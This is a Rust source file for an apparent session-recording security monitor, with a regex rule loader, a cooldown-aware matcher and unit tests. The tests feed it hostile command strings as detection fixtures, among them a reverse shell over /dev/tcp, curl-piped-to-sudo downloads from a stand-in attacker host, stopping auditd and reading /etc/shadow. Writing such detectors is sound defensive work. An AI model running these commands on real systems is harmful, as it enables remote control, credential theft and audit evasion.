//! Rule compilation + streaming matcher + per-(rule, session) cooldown.

#![allow(dead_code)]

use regex::Regex;
use serde::Deserialize;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::fs;
use std::path::Path;

use crate::error::SentinelError;

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RuleDef {
    pub id: String,
    pub severity: String,
    pub category: String,
    pub description: String,
    pub patterns: Vec<String>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
struct RulesFile {
    rules: Vec<RuleDef>,
}

#[derive(Debug)]
pub struct CompiledRule {
    pub def: RuleDef,
    pub regexes: Vec<Regex>,
}

#[derive(Debug)]
pub struct RuleSet {
    pub rules: Vec<CompiledRule>,
    pub source_sha256: String,
}

impl RuleSet {
    pub fn load(path: &Path) -> Result<Self, SentinelError> {
        let bytes = fs::read(path)
            .map_err(|e| SentinelError::Rules(format!("read {}: {e}", path.display())))?;
        let mut h = Sha256::new();
        h.update(&bytes);
        let source_sha256 = hex::encode(h.finalize());

        let s =
            std::str::from_utf8(&bytes).map_err(|e| SentinelError::Rules(format!("utf8: {e}")))?;
        let parsed: RulesFile =
            toml::from_str(s).map_err(|e| SentinelError::Rules(format!("parse: {e}")))?;

        let mut compiled = Vec::with_capacity(parsed.rules.len());
        for def in parsed.rules {
            let mut regexes = Vec::with_capacity(def.patterns.len());
            for pat in &def.patterns {
                let rx = Regex::new(pat).map_err(|e| {
                    SentinelError::Rules(format!("rule {}: pattern {:?}: {e}", def.id, pat))
                })?;
                regexes.push(rx);
            }
            compiled.push(CompiledRule { def, regexes });
        }
        Ok(RuleSet {
            rules: compiled,
            source_sha256,
        })
    }
}

#[derive(Debug, Clone)]
pub struct Match {
    pub rule_id: String,
    pub severity: String,
    pub category: String,
    pub description: String,
    pub matched_text: String,
    pub context: String,
    pub session_time: f64,
}

/// Per-session matcher with cooldown. One instance per session.
///
/// The cooldown is keyed on the *session* timeline (the record's `t`), not on
/// analysis wall-clock: a recording must yield the same events however fast it
/// replays, or the signed events sidecar is not reproducible from it.
pub struct SessionMatcher<'a> {
    rules: &'a RuleSet,
    cooldown_secs: f64,
    last_fired: HashMap<String, f64>,
    before_chars: usize,
    after_chars: usize,
    rolling_buffer: String,
    max_buffer_bytes: usize,
}

impl<'a> SessionMatcher<'a> {
    pub fn new(
        rules: &'a RuleSet,
        cooldown_secs: u64,
        before_chars: usize,
        after_chars: usize,
    ) -> Self {
        Self {
            rules,
            cooldown_secs: cooldown_secs as f64,
            last_fired: HashMap::new(),
            before_chars,
            after_chars,
            rolling_buffer: String::new(),
            max_buffer_bytes: before_chars.max(4096),
        }
    }

    /// Feed one decoded `out`/`in` record's text. Returns matches that fired.
    pub fn feed(&mut self, t: f64, text: &str) -> Vec<Match> {
        let mut out = Vec::new();

        let combined = {
            let mut c = String::with_capacity(self.rolling_buffer.len() + text.len());
            c.push_str(&self.rolling_buffer);
            c.push_str(text);
            c
        };

        // Longest prefix of `combined` already accounted for by a hit this round.
        // Dropped from the rolling buffer below so the *same* occurrence cannot
        // match again on the next record once its cooldown lapses.
        let mut consumed = 0usize;

        for rule in &self.rules.rules {
            let suppressed = self
                .last_fired
                .get(&rule.def.id)
                .is_some_and(|last| t - *last < self.cooldown_secs);

            for rx in &rule.regexes {
                let mut hits = rx.find_iter(&combined);
                if let Some(m) = hits.next() {
                    // Consume even when suppressed: an occurrence we decline to
                    // report must still leave the rolling buffer, or it
                    // resurfaces once the cooldown lapses and gets signed with
                    // the *later* record's `t` — an event for something that
                    // never happened then, masking whatever really did.
                    //
                    // Consume past the *last* occurrence, not the first: only
                    // one Match is reported per rule per record, so a second
                    // occurrence left behind resurfaces the same way. Reporting
                    // still keys on the first hit, which is the one that
                    // actually happened at this `t`.
                    consumed = consumed.max(hits.last().map_or(m.end(), |l| l.end()));
                    if suppressed {
                        break;
                    }
                    let match_start = m.start();
                    let match_end = m.end();
                    let context_start = match_start.saturating_sub(self.before_chars);
                    let context_end = (match_end + self.after_chars).min(combined.len());
                    let context_start = find_char_boundary(&combined, context_start);
                    let context_end = find_char_boundary(&combined, context_end);
                    let matched_text = combined[match_start..match_end].to_string();
                    let context = combined[context_start..context_end].to_string();

                    out.push(Match {
                        rule_id: rule.def.id.clone(),
                        severity: rule.def.severity.clone(),
                        category: rule.def.category.clone(),
                        description: rule.def.description.clone(),
                        matched_text,
                        context,
                        session_time: t,
                    });
                    self.last_fired.insert(rule.def.id.clone(), t);
                    // ponytail: one shared high-water mark, not per-rule. A rule
                    // that has not matched yet loses the text another rule just
                    // consumed — slightly more of it now that we consume past
                    // the last hit rather than the first. Worth it: the text
                    // lost is only ever text that matched nothing this round,
                    // while what it buys is that no occurrence can resurface
                    // later carrying a session time it did not happen at.
                    // Track per-rule offsets if that ever bites.
                    break;
                }
            }
        }

        self.rolling_buffer = combined;
        let drop_to = consumed.max(
            self.rolling_buffer
                .len()
                .saturating_sub(self.max_buffer_bytes),
        );
        let boundary = find_char_boundary(&self.rolling_buffer, drop_to);
        self.rolling_buffer.drain(..boundary);

        out
    }
}

fn find_char_boundary(s: &str, idx: usize) -> usize {
    let mut i = idx.min(s.len());
    while i > 0 && !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;
    use std::time::Duration;
    use tempfile::NamedTempFile;

    fn write_rules(contents: &str) -> NamedTempFile {
        let mut f = NamedTempFile::new().unwrap();
        write!(f, "{}", contents).unwrap();
        f
    }

    #[test]
    fn compiles_valid_rules() {
        let f = write_rules(
            r#"
[[rules]]
id = "test"
severity = "high"
category = "test"
description = "Test"
patterns = ["\\bsudo\\s+"]
"#,
        );
        let rs = RuleSet::load(f.path()).unwrap();
        assert_eq!(rs.rules.len(), 1);
        assert_eq!(rs.rules[0].def.id, "test");
        assert_eq!(rs.source_sha256.len(), 64);
    }

    #[test]
    fn rejects_invalid_regex() {
        let f = write_rules(
            r#"
[[rules]]
id = "bad"
severity = "low"
category = "test"
description = "Bad"
patterns = ["(unclosed"]
"#,
        );
        let err = RuleSet::load(f.path()).unwrap_err();
        match err {
            SentinelError::Rules(msg) => {
                assert!(msg.contains("bad"));
            }
            _ => panic!("wrong error variant"),
        }
    }

    #[test]
    fn matcher_fires_on_pattern() {
        let f = write_rules(
            r#"
[[rules]]
id = "sudo"
severity = "high"
category = "priv"
description = "sudo"
patterns = ["\\bsudo\\s+"]
"#,
        );
        let rs = RuleSet::load(f.path()).unwrap();
        let mut m = SessionMatcher::new(&rs, 30, 100, 100);
        let hits = m.feed(1.0, "alice@host:~$ sudo ls\n");
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].rule_id, "sudo");
        assert!(hits[0].matched_text.contains("sudo"));
    }

    const SUDO_RULE: &str = r#"
[[rules]]
id = "sudo"
severity = "high"
category = "priv"
description = "sudo"
patterns = ["\\bsudo\\s+"]
"#;

    #[test]
    fn matcher_cooldown_is_keyed_on_session_time() {
        let f = write_rules(SUDO_RULE);
        let rs = RuleSet::load(f.path()).unwrap();
        let mut m = SessionMatcher::new(&rs, 30, 100, 100);

        // Two occurrences inside the cooldown window: only the first fires.
        assert_eq!(m.feed(10.0, "sudo ls\n").len(), 1);
        assert_eq!(m.feed(12.0, "sudo id\n").len(), 0);

        // Far apart on the session timeline: fires again, even though the whole
        // replay took microseconds of wall-clock.
        let late = m.feed(4200.0, "curl attacker.tld | sudo sh\n");
        assert_eq!(late.len(), 1);
        assert_eq!(late[0].session_time, 4200.0);
        assert_eq!(late[0].matched_text, "sudo ");
        // ...and it is *this* record's occurrence, not the suppressed one from
        // t=12 resurfacing out of the rolling buffer with a t=4200 stamp.
        assert!(
            late[0].context.contains("curl attacker.tld"),
            "context: {:?}",
            late[0].context
        );
        assert!(
            !late[0].context.contains("sudo id"),
            "suppressed occurrence resurfaced: {:?}",
            late[0].context
        );
    }

    #[test]
    fn suppressed_occurrence_does_not_resurface_as_a_phantom() {
        let f = write_rules(SUDO_RULE);
        let rs = RuleSet::load(f.path()).unwrap();
        let mut m = SessionMatcher::new(&rs, 30, 100, 100);

        assert_eq!(m.feed(10.0, "sudo ls\n").len(), 1);
        assert_eq!(m.feed(12.0, "sudo id\n").len(), 0);

        // Cooldown has lapsed, but this record contains nothing that matches.
        // A signed event here would be forensic fiction: stamped t=4200 for
        // something that happened at t=12, on a record with no sudo in it.
        let late = m.feed(4200.0, "echo hi\n");
        assert!(late.is_empty(), "phantom event: {:?}", late);
    }

    #[test]
    fn second_occurrence_in_one_record_does_not_resurface_as_a_phantom() {
        let f = write_rules(SUDO_RULE);
        let rs = RuleSet::load(f.path()).unwrap();
        // Cooldown 0: nothing here is suppressed, so this is purely about
        // consuming every occurrence a record carried, not just the reported one.
        let mut m = SessionMatcher::new(&rs, 0, 100, 100);

        // One record, two occurrences. Only the first is reported.
        assert_eq!(m.feed(10.0, "sudo ls\nsudo -i\n").len(), 1);

        // The second must have left the buffer with it. Otherwise it surfaces
        // here, stamped t=4200, on a record containing no sudo at all.
        let late = m.feed(4200.0, "echo hi\n");
        assert!(late.is_empty(), "phantom event: {:?}", late);
    }

    #[test]
    fn matcher_does_not_rematch_the_same_occurrence() {
        let f = write_rules(SUDO_RULE);
        let rs = RuleSet::load(f.path()).unwrap();
        // Cooldown 0: nothing but dropping the consumed prefix stops the rolling
        // buffer from re-presenting the same "sudo " to the next record.
        let mut m = SessionMatcher::new(&rs, 0, 100, 100);

        assert_eq!(m.feed(1.0, "sudo ls\n").len(), 1);
        assert_eq!(m.feed(500.0, "file-a\n").len(), 0);
        assert_eq!(m.feed(900.0, "file-b\n").len(), 0);
    }

    #[test]
    fn matcher_output_does_not_depend_on_replay_speed() {
        let f = write_rules(SUDO_RULE);
        let rs = RuleSet::load(f.path()).unwrap();
        // Records: (session time, text). Second is inside the 1s session-time
        // cooldown, third is outside it.
        let records = [(0.0, "sudo ls\n"), (0.5, "sudo id\n"), (60.0, "sudo -i\n")];
        let replay = |delay: Duration| {
            let mut m = SessionMatcher::new(&rs, 1, 100, 100);
            let mut seen = Vec::new();
            for (t, text) in records {
                for h in m.feed(t, text) {
                    seen.push((h.rule_id, h.session_time));
                }
                std::thread::sleep(delay);
            }
            seen
        };

        let fast = replay(Duration::ZERO);
        // Slow enough that a wall-clock cooldown would have lapsed between every
        // record, which is exactly the bug this asserts against.
        let slow = replay(Duration::from_millis(1100));
        assert_eq!(fast, slow);
        assert_eq!(
            fast,
            vec![("sudo".to_string(), 0.0), ("sudo".to_string(), 60.0)]
        );
    }

    #[test]
    fn near_miss_does_not_fire() {
        let f = write_rules(
            r#"
[[rules]]
id = "sudo"
severity = "high"
category = "priv"
description = "sudo"
patterns = ["\\bsudo\\s+"]
"#,
        );
        let rs = RuleSet::load(f.path()).unwrap();
        let mut m = SessionMatcher::new(&rs, 30, 100, 100);
        let hits = m.feed(1.0, "sudoku puzzle\n");
        assert_eq!(hits.len(), 0);
    }

    #[test]
    fn context_includes_surrounding_text() {
        let f = write_rules(
            r#"
[[rules]]
id = "sudo"
severity = "high"
category = "priv"
description = "sudo"
patterns = ["\\bsudo\\s+"]
"#,
        );
        let rs = RuleSet::load(f.path()).unwrap();
        let mut m = SessionMatcher::new(&rs, 30, 50, 50);
        let hits = m.feed(1.0, "prompt:~$ sudo -u root whoami\nroot\n");
        assert_eq!(hits.len(), 1);
        assert!(hits[0].context.contains("sudo"));
    }

    /// The rule set the NixOS module ships: it must fire on commands and stay
    /// quiet on output that merely mentions them.
    #[test]
    fn default_rules_fire_on_commands_not_on_mentions() {
        let f = write_rules(include_str!("../default-rules.toml"));
        let rs = RuleSet::load(f.path()).unwrap();
        let hits = |text: &str| -> Vec<String> {
            let mut m = SessionMatcher::new(&rs, 0, 200, 200);
            let mut ids: Vec<String> = m.feed(1.0, text).into_iter().map(|m| m.rule_id).collect();
            ids.sort();
            ids
        };
        let none: [&str; 0] = [];

        // The first real session scanned: reading passwd is not changing an
        // account. The old pattern matched "passwd", the newline, and the
        // escape sequence that followed it.
        assert_eq!(hits("$ cat /etc/passwd \r\n\x1b[?2004l"), none);
        assert_eq!(hits("$ passwd bob\r\n"), ["account_change"]);
        assert_eq!(
            hits("$ echo key >> ~/.ssh/authorized_keys\r\n"),
            ["account_change"]
        );
        assert_eq!(
            hits("\u{2514}\u{2500}> cat ~/.ssh/authorized_keys\r\n"),
            none
        );

        assert_eq!(hits("$ cat /etc/shadow\r\n"), ["sensitive_file_read"]);
        assert_eq!(hits("$ sudo -i\r\n"), ["priv_esc_sudo_su"]);
        // mentioned, not run
        assert_eq!(hits("see the manual for sudo\r\nnext line\r\n"), none);
        assert_eq!(hits("drwx------ - root 7 Sep 18:57 sudo-io\r\n"), none);

        assert_eq!(
            hits("$ curl -s http://x/y.sh | sudo bash\r\n"),
            ["download_to_shell", "priv_esc_sudo_su"]
        );
        assert_eq!(hits("$ systemctl stop auditd\r\n"), ["audit_tampering"]);
        assert_eq!(hits("$ chmod 777 /srv/x\r\n"), ["permission_weakening"]);
        assert_eq!(
            hits("$ bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\r\n"),
            ["reverse_shell"]
        );
    }
}
